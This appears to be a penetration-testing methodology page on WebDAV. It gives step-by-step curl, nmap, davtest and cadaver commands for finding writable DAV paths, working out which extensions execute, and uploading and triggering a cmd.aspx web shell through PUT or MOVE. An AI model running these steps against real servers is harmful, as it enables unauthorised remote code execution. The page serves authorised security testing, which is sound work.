> **Purpose:** WebDAV turns an HTTP server into a writable file share. When IIS or Apache enables it without restricting methods, an authenticated or anonymous client can `PUT` files into the web root and then request them — which is what turns "file upload" into code execution. Confirm the extension mapping before you spend time on a payload.

## Detect WebDAV

### Step 01 — Confirm the DAV methods

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nmap -p <TARGET_PORT> --script http-webdav-scan <TARGET_IP>
curl -sS -i -X OPTIONS "http://<TARGET_IP>:<TARGET_PORT>/" | grep -iE "^(Allow|DAV|Server):"
curl -sS -i -X OPTIONS "http://<TARGET_IP>:<TARGET_PORT>/<SUBDIR>" | grep -iE "^(Allow|DAV):"
```

**Look for:** `DAV: 1,2` and an `Allow` list containing `PUT`, `MOVE`, `COPY`, `MKCOL`, `PROPFIND` or `DELETE`.
**Decision:** `PUT` or `MOVE` allowed → Step 02. Only `PROPFIND`/`OPTIONS` → read-only DAV; use it for file discovery rather than upload. No DAV headers → this is plain HTTP; move to the upload page instead.
**Next:** Step 02.
**Common mistake:** assuming `OPTIONS` lists every method. Some servers restrict methods per path; repeat the check on each directory you care about.
**Evidence:** the `OPTIONS` response with the `Allow` and `DAV` headers.

### Step 02 — Enumerate the collection

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X PROPFIND -H "Depth: 1" "http://<TARGET_IP>:<TARGET_PORT>/" | head -80
cadaver "http://<TARGET_IP>:<TARGET_PORT>/"
```

**Look for:** file names, timestamps, authors and directories returned by `PROPFIND`, and a `cadaver` prompt that accepts `ls`.
**Decision:** writable directories and interesting files → Step 03. Authentication prompt → try the credentials you already hold before treating it as locked.
**Next:** Step 03.
**Common mistake:** using a browser for `PROPFIND`. Browsers send `GET`; the listing only appears with an explicit `PROPFIND` and a `Depth` header.
**Evidence:** the `PROPFIND` listing and any credentials that worked.

### Step 03 — Test the upload path

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
davtest -url "http://<TARGET_IP>:<TARGET_PORT>/" -auth '<USERNAME>:<PASSWORD>'
```

```bash
curl -sS -X PUT "http://<TARGET_IP>:<TARGET_PORT>/canary-<RANDOM>.txt" --data-binary "webdav-canary"
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/canary-<RANDOM>.txt"
```

**Look for:** `SUCCEED` lines from `davtest`, a `201 Created` on `PUT`, and the canary content on `GET`.
**Decision:** plain text uploads and reads back → find which extensions execute (Step 04). Upload is blocked → try `MOVE`/`COPY` (Step 05) or stop and use the application's own upload feature.
**Next:** Step 04.
**Common mistake:** uploading a shell before confirming that a harmless file survives. If the server rewrites or quarantines uploads, no payload will work.
**Evidence:** the `PUT` status, the `GET` response, and the stored path.

### Step 04 — Find the executed extension

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
for ext in asp aspx php jsp phtml ashx asmx cer; do
  curl -sS -o /dev/null -w "$ext %{http_code}\n" -X PUT \
    "http://<TARGET_IP>:<TARGET_PORT>/probe-<RANDOM>.$ext" --data-binary "probe"
done
```

```bash
curl -sS -i "http://<TARGET_IP>:<TARGET_PORT>/probe-<RANDOM>.aspx" | head -20
```

**Look for:** a `201` on upload and a response that runs the file rather than serving it as text (an error page from the runtime is a good sign).
**Decision:** an extension executes → Step 05. All extensions return the source as text → the server maps no handler in that directory, or an `.htaccess`/`web.config` is required.
**Next:** Step 05.
**Common mistake:** assuming IIS means `.aspx` works everywhere. Request filtering and handler mappings are per-site; test rather than guess.
**Evidence:** the extension matrix with status codes, and the response that proves execution.

### Step 05 — Upload and trigger a payload

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X PUT "http://<TARGET_IP>:<TARGET_PORT>/cmd.aspx" --data-binary @cmd.aspx
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/cmd.aspx?cmd=whoami"
```

```bash
# when PUT is filtered, try COPY/MOVE into an executable directory
curl -sS -X MOVE "http://<TARGET_IP>:<TARGET_PORT>/upload.txt" \
  -H "Destination: http://<TARGET_IP>:<TARGET_PORT>/cmd.aspx"
```

**Look for:** command output from the requested URL, or a runtime error that shows the handler loaded your file.
**Decision:** output returns → RCE; capture it and clean up the file. The handler rejects the payload → request filtering is blocking tokens; use a minimal file and encode the parameter names.
**Next:** evidence capture and cleanup.
**Common mistake:** leaving the shell on the target. Delete it with `DELETE` (or `cadaver rm`) and record that you did.
**Evidence:** the upload request, the URL that executed, the command output and the deletion.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| `PUT` allowed anonymously | Upload canary (Step 03) | Assume execution |
| `DAV` but no `PUT` | `PROPFIND` enumeration (Step 02) | Force an upload |
| Auth prompt | Try known credentials | Brute force first |
| Text uploads work | Extension matrix (Step 04) | Upload a full shell blind |
| `PUT` blocked, `MOVE` allowed | Move into web root (Step 05) | Give up |
| No handler executes | Look for `.config`/`.htaccess` write | Claim RCE from an uploaded file |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `405 Method Not Allowed` | DAV disabled or method blocked | Re-check `OPTIONS`; try another path |
| `401` on `PUT` | Auth required | Use the credentials you hold |
| `403` after upload | Request filtering | Try a different extension or a benign payload |
| File returns as text | No handler mapped | Use an executable directory |
| `PROPFIND` returns empty | Wrong `Depth` or path | Set `Depth: 1`, try the site root |
| Shell deleted immediately | Antivirus on the web root | Use a different path or stop |

## Evidence

- The `OPTIONS` response proving DAV and the allowed methods.
- The upload request, status code and storage path.
- The extension that executed and the command output.
- The deletion of every file you uploaded.

## References

- `man curl`, `nmap --script-help http-webdav-scan`, `davtest -h`.
- OWASP WSTG — testing for WebDAV: <https://owasp.org/www-project-web-security-testing-guide/>
- Microsoft: WebDAV and request filtering on IIS.

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `curl`, `nmap` and `davtest` help output. No target was contacted, so every step is **Documented**. Method permissions and handler mappings are environment dependent; Steps 04–05 are **Conditional** and only run on an authorised lab.
